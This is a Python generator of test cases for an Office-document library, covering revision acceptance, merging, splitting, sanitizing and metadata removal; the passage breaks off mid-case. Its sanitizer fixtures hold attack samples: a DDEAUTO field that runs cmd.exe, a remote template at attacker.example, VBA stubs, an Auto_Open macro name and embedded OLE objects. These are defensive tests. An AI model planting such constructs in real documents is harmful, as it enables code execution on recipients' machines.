"""Cases of the operations that write files (tests/make/make.py). A written file is checked by what it holds: the
sorted part names of the package and what the matching read operation gives for it (the "file" objects; the
Go test reads the file it got the same way)."""
import zipfile
from io import BytesIO

from opc import *  # noqa: F403


def parts_of(data, minus=(), plus=()):
    names = {"/" + n for n in zipfile.ZipFile(BytesIO(data)).namelist()}
    missing = [n for n in minus if n not in names]
    assert not missing, missing
    return sorted((names - set(minus)) | set(plus))


def described(parts, read):
    return {"parts": parts, "read": read}


def rev(kind, id_, text=""):
    return {"kind": kind, "id": str(id_), "author": "Bo", "date": "2026-02-03T00:00:00Z", "text": text}


def mark(id_):
    return f'w:id="{id_}" w:author="Bo" w:date="2026-02-03T00:00:00Z"'


REVISIONS = docx("".join([
    wp(runs=run("Kept ") + f'<w:ins {mark(1)}>' + run("added") + f'</w:ins><w:del {mark(2)}><w:r><w:delText>removed</w:delText></w:r></w:del>'),
    wp(runs=run("Start ") + f'<w:moveFrom {mark(3)}><w:r><w:delText>moved</w:delText></w:r></w:moveFrom>'),
    wp(runs=f'<w:moveTo {mark(4)}>' + run("moved") + '</w:moveTo>'),
    wp(runs=f'<w:r><w:rPr><w:b/><w:rPrChange {mark(5)}><w:rPr/></w:rPrChange></w:rPr><w:t>bold now</w:t></w:r>'),
    wp("Para changed", ppr=f'<w:jc w:val="center"/><w:pPrChange {mark(6)}><w:pPr/></w:pPrChange>'),
    wp("Joined ", ppr=f'<w:rPr><w:del {mark(7)}/></w:rPr>'),
    wp("together", "Heading1"),
    '<w:tbl><w:tblPr/><w:tblGrid><w:gridCol/></w:tblGrid>'
    f'<w:tr><w:trPr><w:ins {mark(8)}/></w:trPr>' + tc(wp("new row")) + '</w:tr>'
    f'<w:tr><w:trPr><w:del {mark(9)}/></w:trPr>' + tc(wp(runs=f'<w:del {mark(10)}><w:r><w:delText>old row</w:delText></w:r></w:del>')) + '</w:tr>'
    '</w:tbl>',
]))

ACCEPTED_BODY = [para("Kept added"), para("Start "), para("moved"), para("bold now"), para("Para changed"),
                 para("Joined together", "Heading1", 1), table([[cell([para("new row")])]])]

REVISIONS_READ = docx_result(ACCEPTED_BODY, revisions=[
    rev("insert", 1, "added"), rev("delete", 2, "removed"), rev("move_from", 3, "moved"), rev("move_to", 4, "moved"),
    rev("format", 5, "bold now"), rev("paragraph", 6), rev("paragraph_mark", 7), rev("row_insert", 8), rev("row_delete", 9, "old row")])


def accept_cases(write):
    cases = [{"note": "every kind of tracked change accepted; the deleted row's own deletion goes with the row", "input": b64(REVISIONS),
              "valid": True, "problems": [], "accepted": 9, "file": described(parts_of(REVISIONS), docx_result(ACCEPTED_BODY))}]
    plain = docx(wp("Nothing tracked"))
    cases.append({"note": "a document without tracked changes", "input": b64(plain), "valid": True, "problems": [], "accepted": 0,
                  "file": described(parts_of(plain), docx_result([para("Nothing tracked")]))})
    cases.append({"note": "a workbook", "input": b64(xlsx([("S", sheet(""), "", "worksheet")])), **invalid("kind")})
    for note, data, problem in bad_files():
        cases.append({"note": note, "input": b64(data), **invalid(problem)})
    write("accept-revisions.json", "acceptRevisions", cases, "Files built by tests/make/make.py.")


DRAW = ('<w:r><w:drawing><wp:inline><wp:extent cx="9525" cy="9525"/><wp:docPr id="1" name="Picture 1" descr="dot"/>'
        '<a:graphic><a:graphicData uri="http://schemas.openxmlformats.org/drawingml/2006/picture"><pic:pic><pic:nvPicPr>'
        '<pic:cNvPr id="0" name="p"/><pic:cNvPicPr/></pic:nvPicPr><pic:blipFill><a:blip r:embed="rImg"/></pic:blipFill><pic:spPr/>'
        '</pic:pic></a:graphicData></a:graphic></wp:inline></w:drawing></w:r>')
SEP = ('<w:footnote w:type="separator" w:id="-1"><w:p><w:r><w:separator/></w:r></w:p></w:footnote>'
       '<w:footnote w:type="continuationSeparator" w:id="0"><w:p><w:r><w:continuationSeparator/></w:r></w:p></w:footnote>')
QUOTE_STYLES = STYLES.replace("</w:styles>", '<w:style w:type="paragraph" w:styleId="Quote"><w:name w:val="Quote"/><w:basedOn w:val="Normal"/></w:style></w:styles>')
HEADER = [("header1.xml", DECL + f'<w:hdr {WORD_NS}>{wp("Base header")}</w:hdr>')]


def compose_cases(write):
    base = docx(wp("Base start") + wp(runs=DRAW), numbering=NUMBERING, media=[("image1.png", BLUE)],
                doc_rels=[("rImg", RT + "image", "media/image1.png")], headers=HEADER)
    part = docx(wp("Part heading", "Heading1") + wp(runs=DRAW) + wp("Quoted", "Quote") +
                wp("Item", ppr='<w:numPr><w:ilvl w:val="0"/><w:numId w:val="1"/></w:numPr>') +
                wp(runs=run("With note") + '<w:r><w:footnoteReference w:id="1"/></w:r>') +
                wp(runs='<w:bookmarkStart w:id="0" w:name="mark"/><w:commentRangeStart w:id="0"/>' + run("Commented") +
                     '<w:commentRangeEnd w:id="0"/><w:r><w:commentReference w:id="0"/></w:r><w:bookmarkEnd w:id="0"/>'),
                styles=QUOTE_STYLES, numbering=NUMBERING, media=[("image1.png", RED)],
                doc_rels=[("rImg", RT + "image", "media/image1.png")],
                footnotes=DECL + f'<w:footnotes {WORD_NS}>{SEP}<w:footnote w:id="1">{wp("The note")}</w:footnote></w:footnotes>',
                comments=DECL + f'<w:comments {WORD_NS}><w:comment w:id="0" w:author="Ana" w:initials="A" w:date="2026-01-02T03:04:05Z">{wp("Note this")}</w:comment></w:comments>')
    base_img = {"part": "/word/media/image1.png", "name": "Picture 1", "description": "dot"}
    new_img = {"part": "/word/media/image1_2.png", "name": "Picture 1", "description": "dot"}
    header = [{"part": "/word/header1.xml", "blocks": [para("Base header")]}]
    merged = docx_result([para("Base start"), para("", images=[base_img]), para("\n"), para("Part heading", "Heading1", 1),
                            para("", images=[new_img]), para("Quoted", "Quote"), para("Item", list_level=0), para("With note"),
                            para("Commented", comments=["1"])],
                           headers=header, footnotes=[{"id": "1", "blocks": [para("The note")]}],
                           comments=[{"id": "1", "author": "Ana", "initials": "A", "date": "2026-01-02T03:04:05Z", "text": "Note this", "anchor": "Commented"}],
                           images=[img("/word/media/image1.png", BLUE), img("/word/media/image1_2.png", RED)])
    cases = [{"note": "a part appended after a page break, with its picture (renamed beside the base's of the same name), a style the base lacks, its list, a footnote, a comment and a bookmark",
              "request": {"base": b64(base), "parts": [{"file": b64(part)}]}, "valid": True, "problems": [],
              "file": described(parts_of(base, plus=["/word/media/image1_2.png", "/word/footnotes.xml", "/word/comments.xml"]), merged)}]
    cyclic = STYLES.replace("</w:styles>", '<w:style w:type="paragraph" w:styleId="A"><w:name w:val="A"/><w:basedOn w:val="B"/></w:style>'
                                         '<w:style w:type="paragraph" w:styleId="B"><w:name w:val="B"/><w:basedOn w:val="A"/></w:style></w:styles>')
    plain = docx(wp("Base"))
    cases.append({"note": "a part whose styles are based on each other in a cycle: both come over once",
                  "request": {"base": b64(plain), "parts": [{"file": b64(docx(wp("Loop", "A"), styles=cyclic))}]}, "valid": True, "problems": [],
                  "file": described(parts_of(plain), docx_result([para("Base"), para("\n"), para("Loop", "A")]))})
    letter = docx(wp("Dear customer") + wp("{{terms}}") + wp("Regards"))
    terms = docx(wp("Term 1") + wp("Term 2"))
    cases.append({"note": "parts inserted at marker paragraphs",
                  "request": {"base": b64(letter), "parts": [{"file": b64(terms), "marker": "{{terms}}"}]}, "valid": True, "problems": [],
                  "file": described(parts_of(letter), docx_result([para("Dear customer"), para("Term 1"), para("Term 2"), para("Regards")]))})
    portrait = docx(wp("Portrait"), headers=HEADER)
    landscape = docx(wp("Landscape"))
    cases.append({"note": "a part appended as a new section keeping its section properties; the base's header goes on",
                  "request": {"base": b64(portrait), "parts": [{"file": b64(landscape), "break": "section"}, {"file": b64(terms), "break": "none"}]},
                  "valid": True, "problems": [],
                  "file": described(parts_of(portrait), docx_result([para("Portrait"), para(""), para("Landscape"), para("Term 1"), para("Term 2")], headers=header))})
    cases.append({"note": "a marker no paragraph has", "request": {"base": b64(letter), "parts": [{"file": b64(terms), "marker": "{{missing}}"}]},
                  "valid": False, "problems": [{"file": 1, "problem": "marker"}]})
    bad = bad_files()
    cases.append({"note": "a part that is a binary Word document", "request": {"base": b64(letter), "parts": [{"file": b64(terms)}, {"file": b64(bad[1][1])}]},
                  "valid": False, "problems": [{"file": 2, "problem": "legacy"}]})
    cases.append({"note": "a base that is a workbook", "request": {"base": b64(xlsx([("S", sheet(""), "", "worksheet")])), "parts": [{"file": b64(terms)}]},
                  "valid": False, "problems": [{"file": 0, "problem": "kind"}]})
    write("compose-docx.json", "composeDocx", cases, "Files built by tests/make/make.py.")


def split_cases(write):
    sep = DECL + f'<w:footnotes {WORD_NS}>{SEP}<w:footnote w:id="1">{wp("Chapter note")}</w:footnote></w:footnotes>'
    book = docx(wp("Preface") + wp("Chapter 1", "Heading1") + wp(runs=run("text 1") + DRAW) + wp("Section 1.1", "Heading2") +
                wp("Chapter 2", "Heading1") + wp(runs=run("text 2") + '<w:r><w:footnoteReference w:id="1"/></w:r>'),
                footnotes=sep, media=[("image1.png", RED)], doc_rels=[("rImg", RT + "image", "media/image1.png")])
    pic = {"part": "/word/media/image1.png", "name": "Picture 1", "description": "dot"}
    no_media = parts_of(book, minus=["/word/media/image1.png"])
    pre = described(no_media, docx_result([para("Preface")]))
    ch1 = described(parts_of(book), docx_result([para("Chapter 1", "Heading1", 1), para("text 1", images=[pic]), para("Section 1.1", "Heading2", 2)],
                                                  images=[img("/word/media/image1.png", RED)]))
    ch2 = described(no_media, docx_result([para("Chapter 2", "Heading1", 1), para("text 2")], footnotes=[{"id": "1", "blocks": [para("Chapter note")]}]))
    cases = [{"note": "split at level 1 headings: each part keeps only the pictures and notes it uses",
              "request": {"file": b64(book), "at": "heading"}, "valid": True, "problems": [], "files": [pre, ch1, ch2]}]
    ch1a = described(parts_of(book), docx_result([para("Chapter 1", "Heading1", 1), para("text 1", images=[pic])], images=[img("/word/media/image1.png", RED)]))
    s11 = described(no_media, docx_result([para("Section 1.1", "Heading2", 2)]))
    cases.append({"note": "split at headings of levels 1 and 2", "request": {"file": b64(book), "at": "heading", "level": 2},
                  "valid": True, "problems": [], "files": [pre, ch1a, s11, ch2]})
    pages = docx(wp("One") + wp(runs='<w:r><w:br w:type="page"/><w:t>Two</w:t></w:r>') + wp(runs='<w:r><w:t>Three</w:t><w:br w:type="page"/></w:r>') + wp("Four"))
    pp = parts_of(pages)
    cases.append({"note": "split at manual page breaks: before a paragraph that starts with one, after one that ends with one",
                  "request": {"file": b64(pages), "at": "page_break"}, "valid": True, "problems": [],
                  "files": [described(pp, docx_result([para("One")])), described(pp, docx_result([para("\nTwo"), para("Three\n")])),
                            described(pp, docx_result([para("Four")]))]})
    sections = docx(wp("S1", ppr='<w:sectPr><w:pgSz w:w="16838" w:h="11906" w:orient="landscape"/></w:sectPr>') + wp("S2"))
    sp_ = parts_of(sections)
    cases.append({"note": "split after section breaks", "request": {"file": b64(sections), "at": "section"}, "valid": True, "problems": [],
                  "files": [described(sp_, docx_result([para("S1")])), described(sp_, docx_result([para("S2")]))]})
    cases.append({"note": "no cut: the whole document", "request": {"file": b64(pages), "at": "section"}, "valid": True, "problems": [],
                  "files": [described(pp, docx_result([para("One"), para("\nTwo"), para("Three\n"), para("Four")]))]})
    cases.append({"note": "a presentation", "request": {"file": b64(pptx([{"xml": ""}])), "at": "heading"}, **invalid("kind")})
    write("split-docx.json", "splitDocx", cases, "Files built by tests/make/make.py.")


def removed(*items):
    """(part, kind, count) items in the order the Gear lists them: by part, then kind."""
    return [{"kind": k, "part": p, "count": n} for p, k, n in sorted(items)]


def stamped(data):
    """The package with a member time, a member comment, an extended-timestamp extra field (APPNOTE.TXT 4.5.3,
    header ID 0x5455) and an archive comment, the ZIP header metadata removeHidden's personal kind removes."""
    src = zipfile.ZipFile(BytesIO(data))
    buf = BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        for i, info in enumerate(src.infolist()):
            if i == 1:
                info.date_time = (2026, 3, 4, 5, 6, 8)
                info.comment = b"edited by Ana"
                info.extra = b"\x55\x54\x05\x00\x01\x00\x00\x00\x00"
            z.writestr(info, src.read(info.filename), zipfile.ZIP_DEFLATED)
        z.comment = b"Ana's laptop"
    return buf.getvalue()


def headers(parts):
    """The personal entry for the ZIP headers: every member Python's zipfile writes records its creating system
    (create_system 3 off Windows), plus the archive comment stamped adds."""
    return ("/", "personal", len(parts) + 1)


def sanitize_cases(write):
    ole = ('<w:r><w:object><v:shape id="ole1"><v:imagedata r:id="rPrev" o:title=""/></v:shape>'
           '<o:OLEObject Type="Embed" ProgID="Package" ShapeID="ole1" DrawAspect="Icon" ObjectID="_1" r:id="rOle"/></w:object></w:r>')
    dde = ('<w:r><w:fldChar w:fldCharType="begin"/></w:r><w:r><w:instrText xml:space="preserve"> DDEAUTO c:\\\\windows\\\\system32\\\\cmd.exe "/k calc" </w:instrText></w:r>'
           '<w:r><w:fldChar w:fldCharType="separate"/></w:r>' + run("cached") + '<w:r><w:fldChar w:fldCharType="end"/></w:r>')
    button = ('<w:r><w:fldChar w:fldCharType="begin"/></w:r><w:r><w:instrText xml:space="preserve"> MACROBUTTON ShowSecret Click here </w:instrText></w:r>'
              '<w:r><w:fldChar w:fldCharType="end"/></w:r>')
    simple_button = '<w:fldSimple w:instr=" MACROBUTTON Go Press to go "/>'
    settings = DECL + f'<w:settings {WORD_NS}><w:attachedTemplate r:id="rTpl"/></w:settings>'
    docm = docx(wp("Macro document") + wp(runs=dde) + wp(runs=run("Then ") + button) + wp(runs=simple_button) + wp(runs=ole) + wp(runs='<w:hyperlink r:id="rLink">' + run("Link") + '</w:hyperlink>'),
                main_ct="application/vnd.ms-word.document.macroEnabled.main+xml", settings=settings,
                media=[("image1.png", RED)],
                doc_rels=[("rVba", MSRT + "vbaProject", "vbaProject.bin"), ("rOle", RT + "oleObject", "embeddings/oleObject1.bin"),
                          ("rPrev", RT + "image", "media/image1.png"), ("rLink", RT + "hyperlink", "https://example.com/", True)],
                root_rels=[("rUI", "http://schemas.microsoft.com/office/2007/relationships/ui/extensibility", "customUI/customUI14.xml")],
                extra=[("word/vbaProject.bin", b"VBA", "application/vnd.ms-office.vbaProject"),
                       ("word/_rels/vbaProject.bin.rels", rels([("rD", "http://schemas.microsoft.com/office/2006/relationships/wordVbaData", "vbaData.xml")]), None),
                       ("word/vbaData.xml", DECL + '<wne:vbaSuppData xmlns:wne="http://schemas.microsoft.com/office/word/2006/wordml"/>', "application/vnd.ms-word.vbaData+xml"),
                       ("word/embeddings/oleObject1.bin", b"OLE", None),
                       ("word/_rels/settings.xml.rels", rels([("rTpl", RT + "attachedTemplate", "https://attacker.example/t.dotm", True)]), None),
                       ("customUI/customUI14.xml", DECL + '<customUI xmlns="http://schemas.microsoft.com/office/2009/07/customui" onLoad="Go"/>', None)])
    clean_body = [para("Macro document"), para("cached"), para("Then Click here"), para("Press to go"), para(""), para("Link")]
    gone = ["/word/vbaProject.bin", "/word/_rels/vbaProject.bin.rels", "/word/vbaData.xml", "/word/embeddings/oleObject1.bin",
            "/word/media/image1.png", "/word/_rels/settings.xml.rels", "/customUI/customUI14.xml"]
    cases = [{"note": "a macro-enabled Word document: VBA project and its data, ribbon customization, attached template, DDEAUTO field, MACROBUTTON fields (replaced by their text), embedded package object with its preview; the hyperlink stays",
              "input": b64(docm), "params": {}, "valid": True, "problems": [], "extension": "docx",
              "removed": removed(("/customUI/customUI14.xml", "macros", 1), ("/word/document.xml", "external", 1), ("/word/document.xml", "macros", 3),
                                 ("/word/embeddings/oleObject1.bin", "embedded", 1), ("/word/settings.xml", "external", 1),
                                 ("/word/vbaData.xml", "macros", 1), ("/word/vbaProject.bin", "macros", 1)),
              "file": described(parts_of(docm, minus=gone), docx_result(clean_body))}]
    cases.append({"note": "hyperlinks only: the link goes, its text and the macros stay", "input": b64(docm), "params": {"remove": ["hyperlinks"]},
                  "valid": True, "problems": [], "extension": "docm", "removed": removed(("/word/document.xml", "hyperlinks", 1)),
                  "file": described(parts_of(docm), docx_result([para("Macro document"), para("cached"), para("Then "), para(""),
                                                                      para("", images=[{"part": "/word/media/image1.png", "name": "ole1"}]), para("Link")],
                                                                     images=[img("/word/media/image1.png", RED)]))})
    ext = DECL + f'<externalLink xmlns="{S}" xmlns:r="{R}"><externalBook r:id="rP"><sheetNames><sheetName val="Other"/></sheetNames></externalBook></externalLink>'
    s1 = sheet('<row r="1">' + c("A1", "5", f="[1]Other!A1") + c("B1", "10", f="A1*2") + '</row>')
    xlsm = xlsx([("Sheet1", s1, "", "worksheet"), ("Macro1", sheet('<row r="1">' + c("A1", "1") + '</row>'), "", "xlMacrosheet")],
                main_ct="application/vnd.ms-excel.sheet.macroEnabled.main+xml",
                names='<definedNames><definedName name="Auto_Open">Macro1!$A$1</definedName><definedName name="Ext">[1]Other!$A$1</definedName>'
                      '<definedName name="Keep">Sheet1!$B$1</definedName></definedNames>',
                extra_wb='<externalReferences><externalReference r:id="rExt"/></externalReferences>',
                extra_rels=[("rVba", MSRT + "vbaProject", "vbaProject.bin"), ("rExt", RT + "externalLink", "externalLinks/externalLink1.xml"),
                            ("rConn", RT + "connections", "connections.xml")],
                extra=[("xl/vbaProject.bin", b"VBA", "application/vnd.ms-office.vbaProject"),
                       ("xl/externalLinks/externalLink1.xml", ext, OX + "spreadsheetml.externalLink+xml"),
                       ("xl/externalLinks/_rels/externalLink1.xml.rels", rels([("rP", RT + "externalLinkPath", "file:///C:/other.xlsx", True)]), None),
                       ("xl/connections.xml", DECL + f'<connections xmlns="{S}"><connection id="1" name="q" type="5" refreshOnLoad="1"/></connections>', OX + "spreadsheetml.connections+xml")])
    wb_read = {"valid": True, "problems": [], "date1904": False, "sheets": [{"name": "Sheet1", "state": "visible", "kind": "worksheet", "merged": [], "rows": [
        {"row": 1, "cells": [xc("A1", "number", "5"), xc("B1", "number", "10", "A1*2")]}], "more": False}],
        "defined_names": [{"name": "Keep", "value": "Sheet1!$B$1"}]}
    cases.append({"note": "a macro-enabled workbook: VBA project, Excel 4.0 macro sheet with its Auto_Open name, a link to another workbook with its formulas and names, a data connection",
                  "input": b64(xlsm), "params": {}, "valid": True, "problems": [], "extension": "xlsx",
                  "removed": removed(("/xl/connections.xml", "external", 1), ("/xl/externalLinks/externalLink1.xml", "external", 1),
                                     ("/xl/macrosheets/sheet2.xml", "macros", 1), ("/xl/vbaProject.bin", "macros", 1),
                                     ("/xl/workbook.xml", "external", 1), ("/xl/workbook.xml", "macros", 2), ("/xl/worksheets/sheet1.xml", "external", 1)),
                  "file": described(parts_of(xlsm, minus=["/xl/vbaProject.bin", "/xl/macrosheets/sheet2.xml", "/xl/externalLinks/externalLink1.xml",
                                                          "/xl/externalLinks/_rels/externalLink1.xml.rels", "/xl/connections.xml"]), wb_read)})
    video = ('<p:pic><p:nvPicPr><p:cNvPr id="4" name="Video"/><p:cNvPicPr/><p:nvPr><a:videoFile r:link="rVid"/></p:nvPr></p:nvPicPr>'
             '<p:blipFill><a:blip r:embed="rPoster"/></p:blipFill><p:spPr/></p:pic>')
    oleframe = ('<p:graphicFrame><p:nvGraphicFramePr><p:cNvPr id="5" name="Object 1"/><p:cNvGraphicFramePr/><p:nvPr/></p:nvGraphicFramePr><p:xfrm/>'
                '<a:graphic><a:graphicData uri="http://schemas.openxmlformats.org/presentationml/2006/ole"><p:oleObj r:id="rOle" progId="Package">'
                '<p:embed/></p:oleObj></a:graphicData></a:graphic></p:graphicFrame>')
    link = sp(6, "Linked text", [("Click", 0)]).replace("<a:r><a:t>Click", '<a:r><a:rPr><a:hlinkClick r:id="rHl"/></a:rPr><a:t>Click')
    deck = pptx([{"xml": video + oleframe + link, "rels": [("rVid", RT + "video", "https://example.com/v.mp4", True), ("rPoster", RT + "image", "../media/poster.png"),
                                                          ("rOle", RT + "oleObject", "../embeddings/oleObject1.bin"), ("rHl", RT + "hyperlink", "https://example.com/", True)]}],
                media=[("poster.png", RED)], extra=[("ppt/embeddings/oleObject1.bin", b"OLE", None)])
    cases.append({"note": "a presentation with a linked video, an embedded object and a hyperlink: the video link and the object go",
                  "input": b64(deck), "params": {}, "valid": True, "problems": [], "extension": "pptx",
                  "removed": removed(("/ppt/embeddings/oleObject1.bin", "embedded", 1), ("/ppt/slides/slide1.xml", "external", 1)),
                  "file": described(parts_of(deck, minus=["/ppt/embeddings/oleObject1.bin"]), {"valid": True, "problems": [], "slides": [
                      {"number": 1, "hidden": False, "layout": "Title and Content", "shapes": [
                          {"name": "Video", "image": {"part": "/ppt/media/poster.png", "name": "Video"}},
                          {"name": "Linked text", "paragraphs": [{"text": "Click", "level": 0}]}], "notes": []}],
                      "images": [img("/ppt/media/poster.png", RED)]})})
    for note, data, problem in bad_files():
        cases.append({"note": note, "input": b64(data), "params": {}, **invalid(problem)})
    write("sanitize.json", "sanitize", cases, "Files built by tests/make/make.py.")


def hidden_cases(write):
    core = core_xml(**{"dc:creator": "Ana", "cp:lastModifiedBy": "Bo", "dc:title": "Secret plan",
                       "dcterms:created": '2026-01-01T00:00:00Z', "dcterms:modified": '2026-01-02T00:00:00Z'})
    core = core.replace("<dcterms:created>", '<dcterms:created xsi:type="dcterms:W3CDTF">').replace("<dcterms:modified>", '<dcterms:modified xsi:type="dcterms:W3CDTF">')
    app = (DECL + '<Properties xmlns="http://schemas.openxmlformats.org/officeDocument/2006/extended-properties"><Template>Normal.dotm</Template>'
           '<TotalTime>42</TotalTime><Pages>1</Pages><Application>Microsoft Office Word</Application><AppVersion>16.0000</AppVersion><Company>ACME</Company></Properties>')
    custom = (DECL + '<Properties xmlns="http://schemas.openxmlformats.org/officeDocument/2006/custom-properties" '
              'xmlns:vt="http://schemas.openxmlformats.org/officeDocument/2006/docPropsVTypes"><property fmtid="{D5CDD505-2E9C-101B-9397-08002B2CF9AE}" pid="2" name="Client"><vt:lpwstr>Big Bank</vt:lpwstr></property>'
              # Legacy sensitivity label properties ([MS-OFFCRYPTO] section 2.6.3), kept unless labels are asked for.
              '<property fmtid="{D5CDD505-2E9C-101B-9397-08002B2CF9AE}" pid="3" name="MSIP_Label_11111111-2222-3333-4444-555555555555_Enabled"><vt:lpwstr>true</vt:lpwstr></property>'
              '<property fmtid="{D5CDD505-2E9C-101B-9397-08002B2CF9AE}" pid="4" name="MSIP_Label_11111111-2222-3333-4444-555555555555_Name"><vt:lpwstr>Confidential</vt:lpwstr></property></Properties>')
    settings = DECL + f'<w:settings {WORD_NS}><w:zoom w:percent="100"/><w:docVars><w:docVar w:name="x" w:val="y"/></w:docVars><w:rsids><w:rsidRoot w:val="00A1"/></w:rsids></w:settings>'
    body = ('<w:p w:rsidR="00A1" w:rsidRDefault="00A1"><w:r w:rsidRPr="00B2"><w:t>Visible</w:t></w:r>' + run(" secret", "<w:vanish/>") + '</w:p>' +
            wp(runs=run("Styled") + run(" hidden", '<w:rStyle w:val="Secret"/>')) +
            wp(runs=run("Old ") + f'<w:ins {mark(1)}>' + run("new") + f'</w:ins><w:del {mark(2)}><w:r><w:delText>gone</w:delText></w:r></w:del>') +
            wp(runs='<w:commentRangeStart w:id="0"/>' + run("Reviewed") + '<w:commentRangeEnd w:id="0"/><w:r><w:commentReference w:id="0"/></w:r>'))
    # A session ID recorded as an element of a style (ECMA-376 Part 1, 17.7.4.14 rsid), as mat2 0.15.0 strips it.
    styles = STYLES.replace('<w:name w:val="Secret"/>', '<w:name w:val="Secret"/><w:rsid w:val="00C3"/>')
    # A glossary document with its own styles (ECMA-376 Part 1, 17.12), web settings, and a sensitivity label part
    # ([MS-OI29500] 3.4.1.5), which goes only when asked for.
    glossary = DECL + f'<w:glossaryDocument {WORD_NS}><w:docParts><w:docPart><w:docPartPr><w:name w:val="Signature"/></w:docPartPr>' \
        f'<w:docPartBody>{wp("Ana, Head of Legal")}</w:docPartBody></w:docPart></w:docParts></w:glossaryDocument>'
    label = DECL + '<clbl:labelList xmlns:clbl="http://schemas.microsoft.com/office/2020/mipLabelMetadata"><clbl:label id="{11111111-2222-3333-4444-555555555555}" enabled="1" method="Standard" siteId="{66666666-7777-8888-9999-000000000000}" removed="0"/></clbl:labelList>'
    doc = stamped(docx(body, styles=styles, core=core, app=app, custom=custom, settings=settings,
                       comments=DECL + f'<w:comments {WORD_NS}><w:comment w:id="0" w:author="Ana">{wp("Private remark")}</w:comment></w:comments>',
                       doc_rels=[("rGloss", RT + "glossaryDocument", "glossary/document.xml"), ("rWeb", RT + "webSettings", "webSettings.xml")],
                       root_rels=[("rLabel", "http://schemas.microsoft.com/office/2020/02/relationships/classificationlabels", "docMetadata/LabelInfo.xml")],
                       extra=[("word/glossary/document.xml", glossary, OX + "wordprocessingml.document.glossary+xml"),
                              ("word/glossary/_rels/document.xml.rels", rels([("rS", RT + "styles", "styles.xml")]), None),
                              ("word/glossary/styles.xml", STYLES, OX + "wordprocessingml.styles+xml"),
                              ("word/webSettings.xml", DECL + f'<w:webSettings {WORD_NS}><w:optimizeForBrowser/></w:webSettings>', OX + "wordprocessingml.webSettings+xml"),
                              ("docMetadata/LabelInfo.xml", label, None)]))
    clean = docx_result([para("Visible"), para("Styled"), para("Old new"), para("Reviewed")])
    word_parts = parts_of(doc, minus=["/word/comments.xml", "/word/glossary/document.xml",
                                      "/word/glossary/_rels/document.xml.rels", "/word/glossary/styles.xml", "/word/webSettings.xml"])
    cases = [{"note": "a Word document with document properties, custom properties, document variables, session IDs, tracked changes, a comment, hidden text, "
                      "a glossary document, web settings, sensitivity labels (a LabelInfo part and legacy custom properties) and ZIP headers with a time, "
                      "comments and an extra field: the labels stay",
              "input": b64(doc), "params": {}, "valid": True, "problems": [], "extension": "docx",
              "removed": removed(("/docProps/app.xml", "metadata", 5), ("/docProps/core.xml", "metadata", 3), ("/docProps/custom.xml", "metadata", 1),
                                 ("/word/comments.xml", "comments", 1), ("/word/document.xml", "comments", 1), ("/word/document.xml", "hidden", 2),
                                 ("/word/document.xml", "personal", 3), ("/word/document.xml", "revisions", 2),
                                 ("/word/settings.xml", "metadata", 1), ("/word/settings.xml", "personal", 2),
                                 ("/word/styles.xml", "personal", 1), ("/word/glossary/document.xml", "hidden", 1),
                                 ("/word/webSettings.xml", "personal", 1), headers(word_parts)),
              "file": described(word_parts, clean)}]
    unread = docx_result([para("Visible secret"), para("Styled hidden"), para("Old new"), para("Reviewed", comments=["0"])],
                         comments=[{"id": "0", "author": "Ana", "text": "Private remark", "anchor": "Reviewed"}],
                         revisions=[rev("insert", 1, "new"), rev("delete", 2, "gone")])
    meta = (("/docProps/app.xml", "metadata", 5), ("/docProps/core.xml", "metadata", 3), ("/docProps/custom.xml", "metadata", 1),
            ("/word/settings.xml", "metadata", 1))
    cases.append({"note": "metadata only: the ZIP headers, glossary, web settings and labels stay", "input": b64(doc), "params": {"remove": ["metadata"]},
                  "valid": True, "problems": [], "extension": "docx", "removed": removed(*meta),
                  "file": described(parts_of(doc), unread)})
    cases.append({"note": "the sensitivity labels, asked for: the LabelInfo part and the label properties go, the other custom property stays",
                  "input": b64(doc), "params": {"remove": ["labels"]}, "valid": True, "problems": [], "extension": "docx",
                  "removed": removed(("/docMetadata/LabelInfo.xml", "labels", 1), ("/docProps/custom.xml", "labels", 2)),
                  "file": described(parts_of(doc, minus=["/docMetadata/LabelInfo.xml"]), unread)})
    cases.append({"note": "metadata and labels: no custom property is left, so the part goes",
                  "input": b64(doc), "params": {"remove": ["metadata", "labels"]}, "valid": True, "problems": [], "extension": "docx",
                  "removed": removed(*meta, ("/docMetadata/LabelInfo.xml", "labels", 1), ("/docProps/custom.xml", "labels", 2)),
                  "file": described(parts_of(doc, minus=["/docMetadata/LabelInfo.xml", "/docProps/custom.xml"]), unread)})
    main = sheet('<row r="1">' + c("A1", "9", f="Lookup!A1") + c("B1", "1") + c("C1", "2") + '</row><row r="2" hidden="1">' + c("A2", "3") + '</row>',
                 before='<cols><col min="3" max="3" hidden="1"/></cols>', after='<pageSetup r:id="rPrint"/><legacyDrawing r:id="rVml"/>')
    comments = DECL + f'<comments xmlns="{S}"><authors><author>Ana</author></authors><commentList><comment ref="B1" authorId="0"><text><t>why?</t></text></comment></commentList></comments>'
    book = xlsx([("Main", main, "", "worksheet"), ("Lookup", sheet('<row r="1">' + c("A1", "9") + '</row>'), "hidden", "worksheet")],
                sheet_rels={1: [("rCom", RT + "comments", "../comments1.xml"), ("rVml", RT + "vmlDrawing", "../drawings/vmlDrawing1.vml"),
                                ("rPrint", RT + "printerSettings", "../printerSettings/printerSettings1.bin")]},
                extra=[("xl/comments1.xml", comments, OX + "spreadsheetml.comments+xml"),
                       ("xl/printerSettings/printerSettings1.bin", b"\\\\PRN-ANA\\Floor 3" + bytes(32), OX + "spreadsheetml.printerSettings"),
                       ("xl/drawings/vmlDrawing1.vml", '<xml xmlns:v="urn:schemas-microsoft-com:vml"/>', "application/vnd.openxmlformats-officedocument.vmlDrawing")])
    book = stamped(book)
    book_parts = parts_of(book, minus=["/xl/comments1.xml", "/xl/drawings/vmlDrawing1.vml", "/xl/worksheets/sheet2.xml", "/xl/worksheets/_rels/sheet1.xml.rels",
                                       "/xl/printerSettings/printerSettings1.bin"])
    cases.append({"note": "a workbook with a hidden sheet a formula points into, a hidden row, a hidden column, a note and printer settings",
                  "input": b64(book), "params": {}, "valid": True, "problems": [], "extension": "xlsx",
                  "removed": removed(("/xl/comments1.xml", "comments", 1), ("/xl/drawings/vmlDrawing1.vml", "comments", 1), ("/xl/workbook.xml", "hidden", 1),
                                     ("/xl/worksheets/sheet1.xml", "hidden", 3), ("/xl/worksheets/sheet2.xml", "hidden", 1),
                                     ("/xl/printerSettings/printerSettings1.bin", "personal", 1), headers(book_parts)),
                  "file": described(book_parts,
